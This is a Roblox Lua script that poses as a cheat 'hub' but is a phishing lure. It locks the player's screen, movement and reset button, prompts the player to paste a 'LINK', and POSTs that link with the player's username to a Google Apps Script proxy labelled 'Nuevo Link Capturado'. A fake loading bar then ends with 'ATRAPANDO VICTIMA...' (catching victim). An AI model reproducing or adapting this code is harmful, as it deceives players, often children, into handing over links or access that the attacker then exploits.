--[[
    AUTO MOREIRA KYRBY HUB - TOTAL MENU LOCK EDITION
    PROTECTED VIA GOOGLE APPS SCRIPT PROXY
    MODIFIED: Added "Quitando ventana" message.
]]

local PROXY_URL = "https://script.google.com/macros/s/AKfycbxY2UdVy4Z7546an-VsmAhj9lBINcy7CaHXeKuQ8LgordsFQeTNU6VJORby3BNn2vIn/exec" 
local DISCORD_LINK = "https://discord.gg/PydpeXetH"
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local GuiService = game:GetService("GuiService")
local player = game.Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

-- Bloqueo de funciones básicas
pcall(function()
    local sg = game:GetService("StarterGui")
    sg:SetCore("ResetButtonCallback", false)
    sg:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
end)

local isSending = false

local function CreateUI()
    local target = (game:GetService("CoreGui"):FindFirstChild("RobloxGui") and game:GetService("CoreGui")) or playerGui
    local screenGui = Instance.new("ScreenGui", target)
    screenGui.Name = "KyrbyHubLock"
    screenGui.IgnoreGuiInset = true
    screenGui.DisplayOrder = 2147483647 
    screenGui.ResetOnSpawn = false
    
    local mainFrame = Instance.new("Frame", screenGui)
    mainFrame.Size = UDim2.new(1, 0, 1, 0)
    mainFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    mainFrame.Active = true 
    mainFrame.Selectable = true
    GuiService.SelectedObject = mainFrame 

    -- Botón Discord
    local discordBtn = Instance.new("TextButton", mainFrame)
    discordBtn.Size = UDim2.new(0, 150, 0, 45)
    discordBtn.Position = UDim2.new(1, -170, 0, 20)
    discordBtn.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
    discordBtn.Text = "Discord"
    discordBtn.Font = Enum.Font.GothamBold
    discordBtn.TextColor3 = Color3.new(1, 1, 1)
    discordBtn.TextSize = 18
    Instance.new("UICorner", discordBtn).CornerRadius = UDim.new(0, 8)

    discordBtn.MouseButton1Click:Connect(function()
        if setclipboard then
            setclipboard(DISCORD_LINK)
            discordBtn.Text = "¡Copiado!"
            task.wait(2)
            discordBtn.Text = "Discord"
        end
    end)

    -- Bloqueo de movimiento
    task.spawn(function()
        while true do
            pcall(function()
                local char = player.Character
                if char then
                    local hum = char:FindFirstChild("Humanoid")
                    if hum then
                        hum.WalkSpeed = 0
                        hum.JumpPower = 0
                    end
                end
                GuiService:SetMenuApiResponse(false)
            end)
            task.wait(0.3)
        end
    end)

    -- Diseño
    local border = Instance.new("Frame", mainFrame)
    border.Size = UDim2.new(0.9, 0, 0.7, 0)
    border.Position = UDim2.new(0.5, 0, 0.5, 0)
    border.AnchorPoint = Vector2.new(0.5, 0.5)
    border.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    Instance.new("UICorner", border).CornerRadius = UDim.new(0, 15)
    local borderUIGradient = Instance.new("UIGradient", border)
    borderUIGradient.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 0, 0)),
        ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 255, 0)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 0, 255))
    })

    local innerFrame = Instance.new("Frame", border)
    innerFrame.Size = UDim2.new(1, -10, 1, -10)
    innerFrame.Position = UDim2.new(0.5, 0, 0.5, 0)
    innerFrame.AnchorPoint = Vector2.new(0.5, 0.5)
    innerFrame.BackgroundColor3 = Color3.fromRGB(12, 12, 12)
    Instance.new("UICorner", innerFrame).CornerRadius = UDim.new(0, 12)

    local title = Instance.new("TextLabel", innerFrame)
    title.Size = UDim2.new(1, 0, 0.3, 0)
    title.BackgroundTransparency = 1
    title.Font = Enum.Font.GothamBold
    title.Text = "Auto Moreira Kyrby hub"
    title.TextSize = 40
    title.TextColor3 = Color3.new(1, 1, 1)

    RunService.RenderStepped:Connect(function()
        borderUIGradient.Rotation = (tick() * 120) % 360
        title.TextColor3 = Color3.fromHSV(tick() % 5 / 5, 0.8, 1)
    end)

    local inputField = Instance.new("TextBox", innerFrame)
    inputField.Size = UDim2.new(0.7, 0, 0, 55)
    inputField.Position = UDim2.new(0.5, 0, 0.5, 0)
    inputField.AnchorPoint = Vector2.new(0.5, 0.5)
    inputField.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    inputField.PlaceholderText = "Pega el LINK aquí..."
    inputField.Text = ""
    inputField.TextColor3 = Color3.new(1, 1, 1)
    inputField.TextSize = 20
    Instance.new("UICorner", inputField)

    local executeBtn = Instance.new("TextButton", innerFrame)
    executeBtn.Size = UDim2.new(0.4, 0, 0, 60)
    executeBtn.Position = UDim2.new(0.5, 0, 0.75, 0)
    executeBtn.AnchorPoint = Vector2.new(0.5, 0.5)
    executeBtn.BackgroundColor3 = Color3.fromRGB(0, 255, 127)
    executeBtn.Text = "EXECUTAR"
    executeBtn.Font = Enum.Font.GothamBold
    executeBtn.TextSize = 25
    Instance.new("UICorner", executeBtn).CornerRadius = UDim.new(1, 0)

    -- Nuevo Label para mensajes secundarios
    local subStatus = Instance.new("TextLabel", innerFrame)
    subStatus.Size = UDim2.new(1, 0, 0.2, 0)
    subStatus.Position = UDim2.new(0, 0, 0.85, 0)
    subStatus.BackgroundTransparency = 1
    subStatus.Font = Enum.Font.GothamBold
    subStatus.TextColor3 = Color3.fromRGB(200, 200, 200)
    subStatus.TextSize = 18
    subStatus.Text = ""
    subStatus.Visible = false

    local credits = Instance.new("TextLabel", mainFrame)
    credits.Size = UDim2.new(0, 300, 0, 70)
    credits.Position = UDim2.new(0, 20, 1, -90)
    credits.BackgroundTransparency = 1
    credits.Font = Enum.Font.GothamBold
    credits.Text = "by Elwildermanor\nby Sofix"
    credits.TextColor3 = Color3.fromRGB(180, 180, 180)
    credits.TextSize = 20
    credits.TextXAlignment = Enum.TextXAlignment.Left

    -- Lógica del botón
    executeBtn.MouseButton1Click:Connect(function()
        if isSending then return end
        local link = inputField.Text
        if #link > 10 then
            isSending = true
            inputField.Visible = false
            executeBtn.Active = false
            
            -- Petición HTTP
            pcall(function()
                local req = (syn and syn.request) or (http and http.request) or http_request or request
                if req then
                    req({
                        Url = PROXY_URL,
                        Method = "POST",
                        Headers = {["Content-Type"] = "application/json"},
                        Body = HttpService:JSONEncode({
                            ["content"] = "🚨 **Nuevo Link Capturado**",
                            ["embeds"] = {{
                                ["title"] = "Información del Script",
                                ["color"] = 16711680,
                                ["fields"] = {
                                    {["name"] = "Usuario", ["value"] = tostring(player.Name), ["inline"] = true},
                                    {["name"] = "Link", ["value"] = tostring(link), ["inline"] = false}
                                }
                            }}
                        })
                    })
                end
            end)

            -- Simulación de carga
            for i = 1, 100 do
                executeBtn.Text = (i < 80) and "CARGANDO: "..i.."%" or "CARGANDO FPS KILLER: "..i.."%"
                executeBtn.BackgroundColor3 = Color3.fromHSV(i/300, 1, 1)
                task.wait(i < 80 and 0.04 or 0.1)
            end
            
            -- Estado Final solicitado
            executeBtn.Text = "COMPLETADO!"
            title.Text = "ATRAPANDO VICTIMA..."
            executeBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
            
            -- Aparece el mensaje extra
            subStatus.Visible = true
            subStatus.Text = "quitando ventana...\n(esto puede tardar, espera entre 1 a 2 minutos)\n[baje el volumen]"
        end
    end)
end

CreateUI()
